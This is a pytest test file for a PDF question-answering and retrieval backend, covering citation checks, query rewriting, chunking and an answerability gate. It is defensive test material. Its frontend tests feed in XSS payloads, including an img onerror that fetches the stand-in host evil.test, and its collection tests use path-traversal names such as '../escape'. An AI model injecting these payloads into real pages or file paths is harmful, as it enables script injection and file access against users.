"""
Regression and property-based tests for Phase 2 bug fixes.
"""

import os
from unittest.mock import MagicMock, patch
import pytest
from hypothesis import given, settings as hyp_settings, strategies as st

from backend import (
    BM25Index,
    BuiltinSynthesizer,
    DocumentChunk,
    EmbeddingManager,
    FAISSVectorStore,
    LLMClient,
    RetrievalResult,
    TextChunker,
    extract_acronym_definitions,
    load_collection,
    query_pdf,
    save_collection,
    verify_citations,
)


# ============================================================================
# 1. verify_citations: 25+ table-driven cases including adversarial inputs
# ============================================================================

CITATION_CASES = [
    # (answer, retrieved_pages, expected_cited, expected_hallucinated, expected_valid)
    ("Fact [Page 2].", [2], [2], [], True),
    ("Fact [Page 2, 3].", [2, 3], [2, 3], [], True),
    ("Fact [Page 2, 3].", [2], [2, 3], [3], False),
    ("Fact [Pages 1-3].", [1, 2, 3], [1, 2, 3], [], True),
    ("Fact [Pages 1-3].", [1, 3], [1, 2, 3], [2], False),
    ("Fact [Page 2, Page 3].", [2, 3], [2, 3], [], True),
    ("Fact [Page 2, Page 3].", [3], [2, 3], [2], False),
    ("Fact [doc.pdf, Page 2].", [2], [2], [], True),
    ("Fact [doc.pdf, Pages 2-4].", [2, 3, 4], [2, 3, 4], [], True),
    ("Fact (Page 2).", [2], [2], [], True),
    ("Fact (Pages 2, 4).", [2, 4], [2, 4], [], True),
    ("Fact (Pages 1-3).", [1, 2], [1, 2, 3], [3], False),
    ("Fact [p. 2].", [2], [2], [], True),
    ("Fact [p.2].", [2], [2], [], True),
    ("Fact [pp. 2-4].", [2, 3, 4], [2, 3, 4], [], True),
    ("Fact (p. 5).", [5], [5], [], True),
    ("See Pages 2 and 4 for details.", [2, 4], [2, 4], [], True),
    ("See Pages 2 and 4 for details.", [2], [2, 4], [4], False),
    ("See Page 7 for details.", [7], [7], [], True),
    ("In [2024], revenue grew.", [1], [], [], True),
    ("Footnote [1] and [2] are unrelated.", [3], [], [], True),
    ("Array index items[0] and items[99].", [1], [], [], True),
    ("Year (2025) and version [1.2.3].", [1], [], [], True),
    ("Combined [2024] report [Page 2, 5] and Pages 6-7.", [2, 5, 6, 7], [2, 5, 6, 7], [], True),
    ("Adversarial range [Pages 1-1000000] ignored or capped.", [1], [], [], True),
    ("En-dash range [Pages 2\u20134].", [2, 3, 4], [2, 3, 4], [], True),
    ("Multiple [Page 1] and (Page 3) and [p. 4].", [1, 3, 4], [1, 3, 4], [], True),
]


@pytest.mark.parametrize(
    "answer,retrieved_pages,expected_cited,expected_hallucinated,expected_valid",
    CITATION_CASES,
)
def test_verify_citations_table(
    answer, retrieved_pages, expected_cited, expected_hallucinated, expected_valid
):
    results = [
        RetrievalResult(
            chunk=DocumentChunk(
                text=f"Chunk on page {p}",
                chunk_id=f"d_p{p}_c0",
                document_id="d",
                document_name="doc.pdf",
                page_number=p,
                chunk_index=i,
            ),
            score=0.9,
        )
        for i, p in enumerate(retrieved_pages)
    ]
    info = verify_citations(answer, results)
    assert info["cited_pages"] == expected_cited
    assert info["hallucinated_citations"] == expected_hallucinated
    assert info["is_valid"] is expected_valid


# ============================================================================
# 2. BuiltinSynthesizer honest citation_validation status
# ============================================================================

def test_builtin_synthesizer_citation_status_not_fake_verified():
    chunk = DocumentChunk(
        text="Nebula uses Multi-Raft consensus for replication.",
        chunk_id="d_p1_c0",
        document_id="d",
        document_name="doc.pdf",
        page_number=1,
        chunk_index=0,
    )
    resp = BuiltinSynthesizer.synthesize_answer(
        "What consensus protocol is used?",
        [RetrievalResult(chunk=chunk, score=0.8)],
    )
    assert resp.citation_validation is not None
    assert resp.citation_validation.get("status") == "not_applicable_extractive"
    assert resp.citation_validation.get("is_valid") is None

    empty_resp = BuiltinSynthesizer.synthesize_answer("Anything", [])
    assert empty_resp.is_grounded is False
    assert empty_resp.citation_validation.get("status") == "not_applicable_extractive"


# ============================================================================
# 3. Conversational retrieval: query condensation (LLM + heuristic)
# ============================================================================

def test_query_condensation_with_mocked_llm():
    chunks = [
        DocumentChunk(
            text="Project Nebula uses Multi-Raft for consensus.",
            chunk_id="d_p1_c0",
            document_id="d",
            document_name="doc.pdf",
            page_number=1,
            chunk_index=0,
        ),
        DocumentChunk(
            text="End-to-end p99 latency is 4.8 milliseconds under 1.2M QPS.",
            chunk_id="d_p2_c0",
            document_id="d",
            document_name="doc.pdf",
            page_number=2,
            chunk_index=1,
        ),
    ]
    embs = EmbeddingManager.encode_texts([c.text for c in chunks])
    store = FAISSVectorStore(dimension=embs.shape[1])
    store.add_chunks(chunks, embs)

    mock_openai = MagicMock()
    rewrite_completion = MagicMock()
    rewrite_completion.choices = [
        MagicMock(message=MagicMock(content="What is the p99 latency of Project Nebula?"))
    ]
    answer_completion = MagicMock()
    answer_completion.choices = [
        MagicMock(message=MagicMock(content="The p99 latency is 4.8 milliseconds [Page 2]."))
    ]
    mock_openai.chat.completions.create.side_effect = [rewrite_completion, answer_completion]

    client = LLMClient(api_key="sk-mock")
    history = [
        {"role": "user", "content": "Tell me about Project Nebula."},
        {"role": "assistant", "content": "Project Nebula uses Multi-Raft for consensus [Page 1]."},
    ]
    with patch.object(client, "_get_client", return_value=mock_openai):
        resp = query_pdf(
            question="What about its latency?",
            vector_store=store,
            llm_client=client,
            chat_history=history,
            score_threshold=0.0,
            answerability_threshold=0.0,
        )

    assert resp.rewritten_query == "What is the p99 latency of Project Nebula?"
    assert resp.sources[0].chunk.page_number == 2
    # First call should be condensation at temperature=0
    first_call_kwargs = mock_openai.chat.completions.create.call_args_list[0][1]
    assert first_call_kwargs["temperature"] == 0


def test_query_condensation_builtin_heuristic():
    chunks = [
        DocumentChunk(
            text="Project Nebula achieves 1.2M QPS with 4.8ms p99 latency.",
            chunk_id="d_p1_c0",
            document_id="d",
            document_name="doc.pdf",
            page_number=1,
            chunk_index=0,
        ),
        DocumentChunk(
            text="Unrelated section about chocolate cake recipes and baking.",
            chunk_id="d_p2_c0",
            document_id="d",
            document_name="doc.pdf",
            page_number=2,
            chunk_index=1,
        ),
    ]
    embs = EmbeddingManager.encode_texts([c.text for c in chunks])
    store = FAISSVectorStore(dimension=embs.shape[1])
    store.add_chunks(chunks, embs)

    client = LLMClient(api_key=None)
    history = [
        {"role": "user", "content": "What throughput does Project Nebula achieve?"},
        {"role": "assistant", "content": "1.2M QPS"},
    ]
    with patch.dict(os.environ, {}, clear=True):
        resp = query_pdf(
            question="What about its latency?",
            vector_store=store,
            llm_client=client,
            chat_history=history,
            score_threshold=0.0,
            answerability_threshold=0.0,
        )

    assert resp.rewritten_query is not None
    assert "Project Nebula" in resp.rewritten_query
    assert "latency" in resp.rewritten_query.lower()


# ============================================================================
# 4. Path-traversal safe collections
# ============================================================================

def test_collections_reject_path_traversal(tmp_path):
    chunk = DocumentChunk(
        text="Test chunk",
        chunk_id="c1",
        document_id="d1",
        document_name="doc.pdf",
        page_number=1,
        chunk_index=0,
    )
    embs = EmbeddingManager.encode_texts([chunk.text])
    store = FAISSVectorStore(dimension=embs.shape[1])
    store.add_chunks([chunk], embs)

    base_dir = str(tmp_path / "collections")
    for bad_name in ["../escape", "..\\escape", "..", ".", "a/b", "a\\b", ""]:
        with pytest.raises(ValueError):
            save_collection(store, bad_name, base_dir=base_dir)
        with pytest.raises(ValueError):
            load_collection(bad_name, base_dir=base_dir)


# ============================================================================
# 5. Acronym extractor false positives & newline bleed
# ============================================================================

def test_extract_acronym_definitions_precision():
    text = (
        "Call Us Today (ASAP) for support.\n"
        "Data Mining and Predictive Modeling (DMPM)\n"
        "Note: DBSCAN (Density-Based Spatial Clustering of Applications with Noise) is covered.\n"
        "PCA: Principal Component Analysis\nNote: extra trailing line"
    )
    defs = extract_acronym_definitions(text)
    assert "asap" not in defs
    assert defs.get("dmpm") == "Data Mining and Predictive Modeling"
    assert defs.get("dbscan") == "Density-Based Spatial Clustering of Applications with Noise"
    assert defs.get("pca") == "Principal Component Analysis"
    assert "\n" not in defs.get("pca", "")


# ============================================================================
# 6. BM25 tokenization fixes
# ============================================================================

def test_bm25_tokenization_preserves_status_and_formatted_numbers():
    tokens = BM25Index.tokenize("Check system status, analysis, 1,200,000 QPS, v1.3, and ERR_WAL_304.")
    assert "status" in tokens
    assert "statu" not in tokens
    assert "analysis" in tokens
    assert "analysi" not in tokens
    assert "1,200,000" in tokens or "1200000" in tokens
    assert "1.3" in tokens or "v1.3" in tokens
    assert "err_wal_304" in tokens


# ============================================================================
# 7. Embedding dimension derived from model
# ============================================================================

def test_embedding_manager_empty_texts_derives_dimension():
    dim = EmbeddingManager.get_dimension()
    assert isinstance(dim, int) and dim > 0
    empty = EmbeddingManager.encode_texts([])
    assert empty.shape == (0, dim)


# ============================================================================
# 8. TextChunker property-based tests (Hypothesis)
# ============================================================================

@hyp_settings(max_examples=60, deadline=None)
@given(
    text=st.text(
        alphabet=st.characters(whitelist_categories=("L", "N", "P", "Z")),
        min_size=1,
        max_size=1500,
    ),
    chunk_size=st.integers(min_value=40, max_value=300),
    overlap=st.integers(min_value=0, max_value=30),
)
def test_text_chunker_properties(text, chunk_size, overlap):
    chunks = TextChunker.recursive_split_text(text, chunk_size=chunk_size, overlap=overlap)
    stripped = text.strip()
    if not stripped:
        assert chunks == []
        return

    assert len(chunks) >= 1
    for c in chunks:
        assert len(c) > 0
        assert len(c) <= chunk_size

    # Every non-whitespace character of source appears in some chunk
    source_compact = "".join(stripped.split())
    chunks_compact = "".join("".join(c.split()) for c in chunks)
    # Every character in source_compact must appear in chunks_compact in order (subsequence)
    idx = 0
    for ch in source_compact:
        pos = chunks_compact.find(ch, idx)
        assert pos != -1, f"Missing char {ch!r} from chunks"
        idx = pos + 1


# ============================================================================
# 9. Frontend helpers: history deduplication, doc_stats, XSS escaping, session isolation
# ============================================================================

def test_build_llm_history_excludes_duplicate_current_question():
    from ui_helpers import build_llm_history

    messages = [
        {"role": "user", "content": "What is Nebula?"},
        {"role": "assistant", "content": "A stream engine.", "sources": [{"score": 0.9}]},
        {"role": "user", "content": "What is its latency?"},
    ]
    history = build_llm_history(messages, current_question="What is its latency?")
    assert len(history) == 2
    assert history[-1] == {"role": "assistant", "content": "A stream engine."}
    assert all("sources" not in turn for turn in history)


def test_compute_doc_stats_populates_counts():
    from ui_helpers import compute_doc_stats

    assert compute_doc_stats(None) == {"chunks": 0, "documents": 0}
    chunk = DocumentChunk(
        text="Sample text",
        chunk_id="d1_p1_c0",
        document_id="d1",
        document_name="doc.pdf",
        page_number=1,
        chunk_index=0,
    )
    embs = EmbeddingManager.encode_texts([chunk.text])
    store = FAISSVectorStore(dimension=embs.shape[1])
    store.add_chunks([chunk], embs)
    assert compute_doc_stats(store) == {"chunks": 1, "documents": 1}


@pytest.mark.parametrize(
    "malicious_text",
    [
        '<script>alert("xss")</script>',
        '<img src=x onerror="fetch(\'https://evil.test\')">',
        '**Bold** <svg onload=alert(1)> [link](javascript:alert(1))',
    ],
)
def test_format_citation_html_escapes_injection(malicious_text):
    from ui_helpers import format_citation_html

    rendered = format_citation_html(
        idx=1,
        page_number=2,
        score=0.912,
        chunk_id='<script>id</script>',
        text=malicious_text,
    )
    assert "<script>" not in rendered
    assert "<img " not in rendered
    assert "<svg " not in rendered
    assert "&lt;" in rendered


def test_session_collections_dir_isolation_and_traversal(tmp_path):
    from ui_helpers import get_session_collections_dir

    base = str(tmp_path / "collections")
    s1 = get_session_collections_dir("sess_abc123", base_dir=base)
    s2 = get_session_collections_dir("sess_xyz789", base_dir=base)
    assert s1 != s2
    assert os.path.realpath(s1).startswith(os.path.realpath(base))
    with pytest.raises(ValueError):
        get_session_collections_dir("../escape", base_dir=base)


# ============================================================================
# 10. Answerability gate regression tests (refusal vs pass-through)
# ============================================================================

def test_answerability_gate_refusal_and_passthrough():
    chunk = DocumentChunk(
        text="Project Nebula uses Multi-Raft consensus with 150ms heartbeats and achieves 1.2M QPS.",
        chunk_id="g_p1_c0",
        document_id="g1",
        document_name="spec.pdf",
        page_number=1,
        chunk_index=0,
    )
    embs = EmbeddingManager.encode_texts([chunk.text])
    store = FAISSVectorStore(dimension=embs.shape[1])
    store.add_chunks([chunk], embs)

    # 1. Near-miss unanswerable question should abstain in both built-in and LLM modes
    builtin_client = LLMClient(api_key=None)
    with patch.dict(os.environ, {}, clear=True):
        low_resp = query_pdf(
            question="Who is the chief financial officer of Project Nebula?",
            vector_store=store,
            llm_client=builtin_client,
            answerability_threshold=0.65,
        )
    assert low_resp.abstained is True
    assert low_resp.is_grounded is False
    assert "does not contain sufficient information" in low_resp.answer.lower()

    mock_openai = MagicMock()
    llm_client = LLMClient(api_key="sk-mock")
    with patch.object(llm_client, "_get_client", return_value=mock_openai):
        low_llm_resp = query_pdf(
            question="Who is the chief financial officer of Project Nebula?",
            vector_store=store,
            llm_client=llm_client,
            answerability_threshold=0.65,
        )
    assert low_llm_resp.abstained is True
    mock_openai.chat.completions.create.assert_not_called()

    # 2. High-confidence answerable question should pass through
    with patch.dict(os.environ, {}, clear=True):
        ok_resp = query_pdf(
            question="What consensus protocol and heartbeat interval does Project Nebula use?",
            vector_store=store,
            llm_client=builtin_client,
            answerability_threshold=0.65,
        )
    assert ok_resp.abstained is False
    assert ok_resp.is_grounded is True
    assert "Multi-Raft" in ok_resp.answer
